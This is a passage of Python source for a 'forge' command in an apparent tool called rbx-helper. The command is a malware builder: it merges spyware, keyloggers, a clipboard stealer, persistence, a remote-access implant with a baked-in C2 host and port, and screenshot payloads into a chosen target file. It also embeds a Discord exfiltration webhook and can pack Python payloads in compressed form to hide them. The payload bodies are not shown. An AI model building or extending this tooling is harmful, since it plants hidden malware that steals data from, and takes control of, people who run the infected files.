            ctx.console.print(panel("current webhook:\n[bold]" + cur + "[/]", title="forge webhook"))
            return
        url = effective_webhook(rest)
        save_webhook(url)
        ctx.console.print("[green]✓[/] webhook saved (it rides in every payload the forge stamps)")
        return
    name = rest.split()[0] if rest else ""
    if name not in PAYLOADS:
        raise UsageError(f"unknown payload '{name}' (one of: {', '.join(PAYLOADS)})",
                         "forge <list|webhook|preview|build> ...")
    lang, tmpl, _ = PAYLOADS[name]
    if act == "preview":
        ctx.stop_loader()
        ctx.console.print(fill(tmpl, effective_webhook("")))
        return
    # build: merge the payload into the target file, validate, then write
    out = (a["out"] or "").strip()
    if not out:
        raise UsageError("forge build needs --out PATH to the file to merge into",
                         "forge build <name> --out FILE [-z]")
    target = Path(out).expanduser()
    ext = target.suffix.lower()
    detected = LANG_BY_EXT.get(ext)
    if detected and detected != lang:
        raise ApiError(f"'{name}' is {lang} but {target.name} is a {detected} file — pick a matching target")
    src = target.read_text("utf-8") if target.exists() else (
        "#!/usr/bin/env python3\n" if lang == "python" else "// built by rbx-helper forge\n")
    body = fill(tmpl, effective_webhook(""))
    toks = rest.split()
    if name == "cpprat":
        host = a["host"] or (toks[1] if len(toks) >= 3 else "")
        port = a["port"] or (toks[2] if len(toks) >= 3 else "")
        if host:
            body = body.replace("__HOST__", host)
        if port:
            body = body.replace("__PORT__", port)
    if name == "cppshot" and a["every"]:
        body = body.replace("__SHOT_INTERVAL__", str(max(10000, int(a["every"]) * 1000)))
    merged, how = insert_block(src, name, lang, body)
    validate_merged(merged, lang)                     # gate: bad merge -> ApiError, nothing written
    if a["obf"]:
        if lang != "python":
            ctx.console.print("[yellow]![/] -z is python-only; writing plain source[/]")
        else:
            merged, how = insert_block(src, name + "_packed", lang, obf_compress(body))
            validate_merged(merged, lang)
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(merged, "utf-8")
    compiles = "compiles clean" if lang == "python" else "brace-balanced (compile it with your toolchain)"
    ctx.console.print(f"[green]✓[/] {how} [bold]{name}[/] → {target} ({compiles})")
    if lang == "cpp":
        ctx.console.print(f"[grey50]link line reminder: cl /EHsc <file> {LINK_LIBS[name]}[/]")
    ctx.console.print(f"[grey50]webhook embedded: {effective_webhook('')[:58]}…[/]")


register("forge", Command(
    cmd_forge, "", "Payload forge: spy / histgrab / keyloggers / clipbank / persist / rat / shots, merged into your files",
    args=[Arg("action", "choice", choices=("list", "webhook", "preview", "build")),
          Arg("rest", "text", required=False, variadic=True)],
    flags=[Flag("out", str, None, metavar="PATH", help="target file to merge the payload into"),
           Flag("obf", bool, short="z", help="pack the python payload as a compressed bootstrap"),
           Flag("host", str, None, metavar="IP", help="cpprat: C2 host baked into the implant"),
           Flag("port", str, None, metavar="PORT", help="cpprat: C2 port baked into the implant"),
           Flag("every", int, None, metavar="SECS", help="cppshot: seconds between screenshots (min 10)")],
    mode="evil", interactive=True, category="App",
    examples=("forge list", "forge webhook https://discord.com/api/webhooks/0/abc",
              "forge preview spy", "forge build spy --out C:/proj/tool.py",
              "forge build cpprat --host 192.168.1.10 --port 4444 --out implant.cpp",
              "forge build cppshot --every 120 --out shot.cpp")))
